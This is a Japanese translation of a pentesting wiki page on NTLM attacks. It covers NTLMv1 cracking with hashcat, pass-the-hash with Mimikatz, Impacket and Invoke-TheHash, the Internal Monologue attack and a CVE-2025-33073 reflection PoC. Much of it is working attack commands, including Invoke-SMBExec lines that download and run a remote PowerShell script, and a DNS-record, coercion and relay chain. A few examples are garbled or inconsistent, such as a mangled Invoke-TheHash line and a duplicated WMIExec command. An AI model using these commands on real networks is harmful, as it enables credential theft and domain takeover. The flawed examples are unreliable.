# NTLM

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>基本情報

**Windows XP および Server 2003**が稼働している環境では、LM（Lan Manager）ハッシュが使用されますが、これらは簡単に解読されることが広く知られています。特定のLMハッシュである`AAD3B435B51404EEAAD3B435B51404EE`は、LMが使用されていないことを示し、空文字列のハッシュを表します。

既定では、**Kerberos**認証プロトコルが主な認証方法として使用されます。特定の状況では、NTLM（NT LAN Manager）が使用されます。たとえば、Active Directoryがない場合、ドメインが存在しない場合、設定不備によりKerberosが機能しない場合、または有効なホスト名ではなくIPアドレスを使って接続しようとした場合です。

ネットワークパケットに **「NTLMSSP」** ヘッダーが含まれている場合、NTLM認証が行われていることを示します。

認証プロトコル（LM、NTLMv1、NTLMv2）は、`%windir%\Windows\System32\msv1\_0.dll`にある特定のDLLによってサポートされています。

**要点**：

- LMハッシュには脆弱性があり、空のLMハッシュ（`AAD3B435B51404EEAAD3B435B51404EE`）はLMが使用されていないことを示します。
- 既定の認証方法はKerberosで、NTLMは特定の条件下でのみ使用されます。
- NTLM認証パケットは、「NTLMSSP」ヘッダーによって識別できます。
- LM、NTLMv1、NTLMv2の各プロトコルは、システムファイル`msv1\_0.dll`によってサポートされています。

## <span class="translation-source-anchor" id="lm-ntlmv1-and-ntlmv2"></span>LM、NTLMv1、NTLMv2

使用するプロトコルを確認および設定できます：

### GUI

_secpol.msc_ を実行し、［ローカル ポリシー］->［セキュリティ オプション］->［ネットワーク セキュリティ: LAN Manager 認証レベル］を開きます。レベルは0から5までの6段階です。

![LM、NTLMv1、NTLMv2 - GUI：secpol.mscを実行 - ローカル ポリシー - セキュリティ オプション - ネットワーク セキュリティ: LAN Manager 認証レベル。レベルは0から5までの6段階](<../../images/image (919).png>)

### <span class="translation-source-anchor" id="registry"></span>レジストリ

これにより、レベル5に設定されます：

```
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa\ /v lmcompatibilitylevel /t REG_DWORD /d 5 /f
```

設定可能な値：

```
0 - Send LM & NTLM responses
1 - Send LM & NTLM responses, use NTLMv2 session security if negotiated
2 - Send NTLM response only
3 - Send NTLMv2 response only
4 - Send NTLMv2 response only, refuse LM
5 - Send NTLMv2 response only, refuse LM & NTLM
```

## <span class="translation-source-anchor" id="basic-ntlm-domain-authentication-scheme"></span>基本的なNTLMドメイン認証方式

1. **ユーザー**が自分の**資格情報**を入力します
2. クライアントマシンが**認証要求を送信**し、**ドメイン名**と**ユーザー名**を送信します
3. **サーバー**が**チャレンジ**を送信します
4. **クライアントは**パスワードのハッシュを鍵として**チャレンジ**を暗号化し、応答として送信します
5. **サーバーは** **ドメインコントローラー**に**ドメイン名、ユーザー名、チャレンジ、応答**を送信します。Active Directoryが構成されて**いない**場合、またはドメイン名がサーバー名と同じ場合、資格情報は**ローカルで検証**されます。
6. **ドメインコントローラーはすべてが正しいかを確認し**、その情報をサーバーに送信します

**サーバー**と**ドメインコントローラー**は、ドメインコントローラーがサーバーのパスワード（**NTDS.DIT**データベース内に保存されています）を知っているため、**Netlogon**サーバー経由で**セキュアチャネル**を確立できます。

### <span class="translation-source-anchor" id="local-ntlm-authentication-scheme"></span>ローカルNTLM認証方式

認証の仕組みは**前述と同じですが**、**サーバー**は**SAM**ファイル内に、認証を試みるユーザーの**ハッシュ**を保持しています。そのため、ドメインコントローラーに問い合わせる代わりに、**サーバー自身が**ユーザーを認証できるかどうかを確認します。

### <span class="translation-source-anchor" id="ntlmv1-challenge"></span>NTLMv1チャレンジ

**チャレンジの長さは8バイト**で、**応答の長さは24バイト**です。

**NTハッシュ（16バイト）** を**7バイトずつ3つの部分**に分割します（7B + 7B + （2B+0x00\*5））。**最後の部分はゼロで埋められます**。次に、**チャレンジ**を各部分で**個別に暗号化**し、暗号化された**結果の**バイト列を**連結**します。合計：8B + 8B + 8B = 24バイト。

**問題点**：

- **ランダム性**の欠如
- 3つの部分は、NTハッシュを特定するために**個別に攻撃できます**
- **DESは解読可能**
- 3番目の鍵は常に**5つのゼロ**で構成されます。
- **同じチャレンジ**を使うと、**応答**も**同じ**になります。そのため、被害者への**チャレンジ**として「**1122334455667788**」という文字列を送り、**事前計算済みのレインボーテーブル**を使って応答を攻撃できます。

### <span class="translation-source-anchor" id="ntlmv1-attack"></span>NTLMv1攻撃

制約なしの委任は現代の環境ではあまり一般的ではありませんが、アクセス可能な**Print Spoolerサービス**を悪用して、そのようなホストへの認証を強制できる場合があります。

AD上ですでに利用できる認証情報やセッションを悪用して、プリンターに**認証を要求させ**、**自分が制御するホスト**に対して認証させることができます。次に、`metasploit auxiliary/server/capture/smb`または`responder`を使用して、**認証チャレンジを1122334455667788に設定**し、認証試行をキャプチャします。それが**NTLMv1**を使用して行われた場合、**解読できます**。\
`responder`を使用している場合は、**フラグ`--lm`を使用して**、**認証**を**ダウングレード**してみてください。\
_この手法では、NTLMv1を使用して認証する必要があります（NTLMv2は使用できません）。_

プリンターは認証時にコンピューターアカウントを使用することを覚えておいてください。コンピューターアカウントには**長くランダムなパスワード**が設定されているため、一般的な**辞書**を使っても**おそらく解読できません**。ただし、**NTLMv1**認証では**DESが使用されます**（[詳細はこちら](#ntlmv1-challenge)）。そのため、DESの解読に特化したサービスを使えば解読できます（たとえば、[https://crack.sh/](https://crack.sh)や[https://ntlmv1.com/](https://ntlmv1.com)を利用できます）。

### <span class="translation-source-anchor" id="ntlmv1-attack-with-hashcat"></span>Hashcatを使ったNTLMv1攻撃

NTLMv1は[NTLMv1 Multi Tool](https://github.com/evilmog/ntlmv1-multi)を使って攻撃することもできます。このツールは、取得したNTLMv1メッセージをHashcatに適した形式に変換します。<sup>[[1]](#references)</sup>

次のコマンドを実行すると

```bash
python3 ntlmv1.py --ntlmv1 hashcat::DUSTIN-5AA37877:76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595:1122334455667788
```

以下のように出力されます。

```bash
['hashcat', '', 'DUSTIN-5AA37877', '76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D', '727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595', '1122334455667788']

Hostname: DUSTIN-5AA37877
Username: hashcat
Challenge: 1122334455667788
LM Response: 76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D
NT Response: 727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
CT1: 727B4E35F947129E
CT2: A52B9CDEDAE86934
CT3: BB23EF89F50FC595

To Calculate final 4 characters of NTLM hash use:
./ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

To crack with hashcat create a file with the following contents:
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788

To crack with hashcat:
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1

To Crack with crack.sh use the following token
NTHASH:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
```

次の内容でファイルを作成します。

```bash
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788
```

Hashcatを実行します（hashtopolisなどのツールを使って分散処理するのが最適です）。そうしないと、完了までに数日かかります。

```bash
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1
```

この例ではパスワードがpasswordだと分かっているため、デモ用に答えを使って進めます。

```bash
python ntlm-to-des.py --ntlm b4b9b02e6f09a9bd760f388b67351e2b
DESKEY1: b55d6d04e67926
DESKEY2: bcba83e6895b9d

echo b55d6d04e67926>>des.cand
echo bcba83e6895b9d>>des.cand
```

次に、hashcat-utilitiesを使って、解読したDESキーをNTLMハッシュの各部分に変換します。

```bash
./hashcat-utils/src/deskey_to_ntlm.pl b55d6d05e7792753
b4b9b02e6f09a9 # this is part 1

./hashcat-utils/src/deskey_to_ntlm.pl bcba83e6895b9d
bd760f388b6700 # this is part 2
```

最後の部分です。

```bash
./hashcat-utils/src/ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

586c # this is the last part
```

それらを結合します。

```bash
NTHASH=b4b9b02e6f09a9bd760f388b6700586c
```

### <span class="translation-source-anchor" id="ntlmv2-challenge"></span>NTLMv2チャレンジ

**チャレンジの長さは8バイト**で、**2つの応答が送信されます**。一方は**24バイト**で、もう**一方**の長さは**可変**です。

**最初の応答**は、**クライアントとドメイン**で構成される**文字列**を、**HMAC_MD5**で暗号化して生成され、**NTハッシュ**の**MD4ハッシュ**を**キー**として使用します。次に、その**結果**を**キー**として、**チャレンジ**を**HMAC_MD5**で暗号化します。これに**8バイトのクライアントチャレンジが追加されます**。合計：24バイト。

**2つ目の応答**は、**複数の値**（新しいクライアントチャレンジや、**リプレイ攻撃**を防ぐための**タイムスタンプ**など）を使って生成されます。

**認証交換に成功したパケットを含むPCAP**がある場合は、ドメイン、ユーザー名、サーバーチャレンジ、NTLMv2応答を抽出し、キャプチャをHashcat用に整形して、モード`5600`でパスワードの復元を試みてください。アーカイブされた実践的な手順書にはパケットフィールドの抽出手順が掲載されています。一方、Hashcatの例では現在受け入れられる形式が定義されています。<sup>[[2]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pass-the-hash"></span>パス・ザ・ハッシュ

**被害者のハッシュを取得したら**、それを使って**なりすます**ことができます。\
その**ハッシュ**を使って**NTLM認証を** **実行**する**ツール**を使うか、**あるいは**新しい**sessionlogon**を作成し、その**ハッシュ**を**LSASS**内に**注入**することもできます、そうすれば、**NTLM認証が実行されるたびに**、その**ハッシュが使用されます。** 後者の方法はmimikatzが行うものです。

**コンピューターアカウントを使っても、Pass-the-Hash攻撃を実行できることを忘れないでください。**

### **Mimikatz**

**管理者として実行する必要があります**

```bash
Invoke-Mimikatz -Command '"sekurlsa::pth /user:username /domain:domain.tld /ntlm:NTLMhash /run:powershell.exe"'
```

これは現在のローカルユーザーとしてプロセスを起動し、LSASSは指定された資格情報を、そのユーザーによる送信ネットワークログオンに関連付けます。その後、`runas /netonly`と同様に、平文のパスワードを知らなくても、指定されたユーザーとしてネットワークリソースにアクセスできます。

### <span class="translation-source-anchor" id="pass-the-hash-from-linux"></span>LinuxからのPass-the-Hash

LinuxからPass-the-Hashを使って、Windowsマシン上でコードを実行できます。\
[**Impacket PsExecを使ったPass-the-Hashによる実行例をご覧ください。**](../lateral-movement/psexec-and-winexec.md#impacket-psexecpy-psexec-like)

### <span class="translation-source-anchor" id="impacket-windows-compiled-tools"></span>ImpacketのWindows用コンパイル済みツール

[ImpacketのWindows用バイナリはこちらからダウンロード](https://github.com/ropnop/impacket_static_binaries/releases/tag/0.9.21-dev-binaries)できます。

- **psexec_windows.exe** `C:\AD\MyTools\psexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.my.domain.local`
- **wmiexec.exe** `wmiexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local`
- **atexec.exe**（この場合はコマンドを指定する必要があります。対話型シェルを取得するには、cmd.exeとpowershell.exeは使用できません）`C:\AD\MyTools\atexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local 'whoami'`
- Impacketのバイナリはほかにもいくつかあります...

### Invoke-TheHash

PowerShellスクリプトはこちらから入手できます: [https://github.com/Kevin-Robertson/Invoke-TheHash](https://github.com/Kevin-Robertson/Invoke-TheHash)<sup>[[3]](#references)</sup>

#### Invoke-SMBExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-WMIExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-SMBClient

```bash
Invoke-SMBClient -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 [-Action Recurse] -Source \\dcorp-mgmt.my.domain.local\C$\ -verbose
```

#### Invoke-SMBEnum

```bash
Invoke-SMBEnum -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 -Target dcorp-mgmt.dollarcorp.moneycorp.local -verbose
```

#### Invoke-TheHash

この関数は前述の各モードを組み合わせたものです。**複数のホスト**を指定したり、特定のターゲットを除外したり、_SMBExec、WMIExec、SMBClient_ または _SMBEnum_ を選択したりできます。**SMBExec**または**WMIExec**を _**Command**_ パラメーターなしで選択した場合、十分な権限があるかどうかのみを確認します。

```
Invoke-TheHash -Type WMIExec -Target 192.168.100.0/24 -TargetExclude 192.168.100.50 -Username Administ -ty    h F6F38B793DB6A94BA04A52F1D3EE92F0
```

### <span class="translation-source-anchor" id="evil-winrm-pass-the-hash"></span>[Evil-WinRMによるハッシュパス攻撃](../../network-services-pentesting/5985-5986-pentesting-winrm.md#using-evil-winrm)

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Windows Credentials Editor（WCE）

**管理者として実行する必要があります**

このツールは、mimikatzと同じ処理（LSASSメモリの変更）を行います。

```
wce.exe -s <username>:<domain>:<hash_lm>:<hash_nt>
```

### <span class="translation-source-anchor" id="manual-windows-remote-execution-with-username-and-password"></span>ユーザー名とパスワードを使った、手動でのWindowsリモート実行


{{#ref}}
../lateral-movement/
{{#endref}}

## <span class="translation-source-anchor" id="extracting-credentials-from-a-windows-host"></span>Windowsホストからの認証情報の抽出

詳しくは、[**Windows認証情報の窃取**](../stealing-credentials/README.md)をご覧ください。

## <span class="translation-source-anchor" id="internal-monologue-attack"></span>Internal Monologue攻撃

Internal Monologue攻撃は、**LSASSプロセスと直接やり取りすることなく**、攻撃者が被害者のマシンからNTLMハッシュを取得できる、ステルス性の高い認証情報抽出手法です。メモリからハッシュを直接読み取るMimikatzは、エンドポイントセキュリティソリューションやCredential Guardによって頻繁にブロックされます。一方、この攻撃では、Security Support Provider Interface（SSPI）を介した**NTLM認証パッケージ（MSV1_0）へのローカル呼び出し**を利用します。まず攻撃者は、NetNTLMv1を使用できるように、**NTLMの設定をダウングレード**します（LMCompatibilityLevel、NTLMMinClientSec、RestrictSendingNTLMTrafficなど）。次に、実行中のプロセスから取得した既存のユーザートークンになりすまし、既知のチャレンジを使用してNetNTLMv1レスポンスを生成するため、ローカルでNTLM認証を実行します。<sup>[[4]](#references)</sup>

これらのNetNTLMv1レスポンスを取得すると、攻撃者は**事前計算済みのレインボーテーブル**を使って元のNTLMハッシュをすばやく復元し、横展開のためのPass-the-Hash攻撃をさらに実行できます。重要なのは、Internal Monologue攻撃はネットワークトラフィックを生成せず、コードを注入せず、メモリを直接ダンプすることもないため、ステルス性を維持できる点です。そのため、Mimikatzなどの従来の手法と比べて、ディフェンダーによる検出が困難です。

セキュリティポリシーによってNetNTLMv1が禁止されている場合、攻撃者はNetNTLMv1レスポンスを取得できない可能性があります。

このケースに対応するため、Internal Monologueツールは更新されました。`AcceptSecurityContext()`を使用してサーバートークンを動的に取得し、NetNTLMv1に失敗した場合でも**NetNTLMv2レスポンスを取得**できるようになりました。NetNTLMv2の解読ははるかに困難ですが、限られたケースでは、リレー攻撃やオフラインの総当たり攻撃につながる可能性があります。

PoCは **[https://github.com/eladshamir/Internal-Monologue](https://github.com/eladshamir/Internal-Monologue)** にあります。<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ntlm-relay-and-responder"></span>NTLMリレーとResponder

**これらの攻撃の実行方法について、詳しいガイドはこちらをご覧ください：**


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="parse-ntlm-challenges-from-a-network-capture"></span>ネットワークキャプチャからNTLMチャレンジを解析する

**使用できるものは** [**https://github.com/mlgualtieri/NTLMRawUnHide**](https://github.com/mlgualtieri/NTLMRawUnHide)です

## <span class="translation-source-anchor" id="ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073"></span>シリアライズされたSPNを介したNTLMおよびKerberosの*リフレクション*（CVE-2025-33073）

Windowsには、ホストから発生したNTLM（またはKerberos）認証を**同じ**ホストにリレーしてSYSTEM権限を取得する*リフレクション*攻撃を防ぐための、複数の緩和策が用意されています。  

Microsoftは、MS08-068（SMB→SMB）、MS09-013（HTTP→SMB）、MS15-076（DCOM→DCOM）およびその後のパッチにより、公開されていた攻撃チェーンの大半を阻止しましたが、**CVE-2025-33073**は、*マーシャリングされた*（シリアル化された）ターゲット情報を含む**SMBクライアントのサービスプリンシパル名（SPN）の切り詰め処理**を悪用すれば、依然として保護を回避できることを示しています。<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="tldr-of-the-bug"></span>この脆弱性の要約
1. 攻撃者は、マーシャリングされたSPNをラベルに埋め込んだ**DNS Aレコード**を登録します。例：
   `srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA → 10.10.10.50`
2. 被害者を誘導し、PetitPotamやDFSCoerceなどを使って、そのホスト名に対する認証を行わせます。
3. SMBクライアントがターゲット文字列`cifs/srv11UWhRCAAAAA…`を`lsasrv!LsapCheckMarshalledTargetInfo`に渡すと、`CredUnmarshalTargetInfo`の呼び出しによってシリアル化されたデータが**取り除かれ**、**`cifs/srv1`** が残ります。
4. `msv1_0!SspIsTargetLocalhost`（またはKerberosの同等機能）は、短縮されたホスト部分がコンピューター名（`SRV1`）と一致するため、ターゲットを*localhost*と判定します。
5. その結果、サーバーは`NTLMSSP_NEGOTIATE_LOCAL_CALL`を設定し、**LSASSのSYSTEMアクセストークン**をコンテキストに注入します（Kerberosでは、SYSTEMのマークが付いたサブセッションキーが作成されます）。
6. その認証を`ntlmrelayx.py` **または** `krbrelayx.py`でリレーすると、同じホスト上で完全なSYSTEM権限を取得できます。<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="quick-poc"></span>簡易PoC
```bash
# Add malicious DNS record
dnstool.py -u 'DOMAIN\\user' -p 'pass' 10.10.10.1 \
          -a add -r srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA \
          -d 10.10.10.50

# Trigger authentication
PetitPotam.py -u user -p pass -d DOMAIN \
             srv11UWhRCAAAAAAAAAAAAAAAAA… TARGET.DOMAIN.LOCAL

# Relay listener (NTLM)
ntlmrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support

# Relay listener (Kerberos) – remove NTLM mechType first
krbrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support
```

### <span class="translation-source-anchor" id="patch--mitigations"></span>パッチと緩和策
* **CVE-2025-33073**のKBパッチは、`mrxsmb.sys::SmbCeCreateSrvCall`にチェックを追加し、ターゲットにマーシャリング情報が含まれるSMB接続（`CredUnmarshalTargetInfo` ≠ `STATUS_INVALID_PARAMETER`）をブロックします。<sup>[[5]](#references)[[6]](#references)</sup>
* SMBリレー先では**SMB署名**を強制してください。それ以外の接続先については、そのプロトコル固有の署名またはExtended Protectionの要件とパッチ適用状況を確認してください。SMB署名だけでは、HTTPS経由のWinRMリレーが可能かどうかは判断できません。
* `*<base64>...*`のようなDNSレコードを監視し、認証を強制させる手段（PetitPotam、DFSCoerce、AuthIPなど）をブロックしてください。

### <span class="translation-source-anchor" id="detection-ideas"></span>検出のアイデア
* クライアントIPとサーバーIPが異なる場合の`NTLMSSP_NEGOTIATE_LOCAL_CALL`を含むネットワークキャプチャ。
* サブセッションキーを含み、クライアントプリンシパルがホスト名と一致するKerberos AP-REQ。
* Windowsイベント4624/4648のSYSTEMログオン直後に、同じホストからリモートSMB書き込みが発生していること。<sup>[[5]](#references)</sup>

シリアル化されたターゲット情報を含むDNS名を使うと、強制認証を攻撃者へ誘導し、AD CSのWeb登録エンドポイントへの**クロスプロトコルリレー**を行える場合もあります。これは同一ホストへのリフレクションとは別の結果です。[ESC8の登録条件](../active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)、DNS書き込み権限、認証を強制する経路、およびターゲットのパッチ適用状況をそれぞれ個別に評価する必要があります。

**2026年3月**のローカルリフレクション亜種では、**SMB任意ポート**と**TCP接続の再利用**を悪用して`NT AUTHORITY\SYSTEM`に到達します。詳しくはこちら：

{{#ref}}
../windows-local-privilege-escalation/local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>参考資料
- [1] [evilmog/ntlmv1-multi – NTLMv1マルチツール](https://github.com/evilmog/ntlmv1-multi)
- [2] [Hashcatのサンプルハッシュ – NetNTLMv2（モード5600）](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [3] [Kevin-Robertson/Invoke-TheHash – PowerShell Pass The Hash ユーティリティ](https://github.com/Kevin-Robertson/Invoke-TheHash)
- [4] [内部モノローグ攻撃：LSASSに触れることなくNTLMハッシュを取得する](https://github.com/eladshamir/Internal-Monologue)
- [5] [NTLMリフレクションは死んだ、NTLMリフレクション万歳!](https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025)
- [6] [MSRC – CVE-2025-33073](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-33073)
- [7] [NTLMv2ハッシュのクラック – 801Labs（インターネットアーカイブ）](https://web.archive.org/web/20211206031936/http://www.801labs.org/research-portal/post/cracking-an-ntlmv2-hash/)

{{#include ../../banners/hacktricks-training.md}}
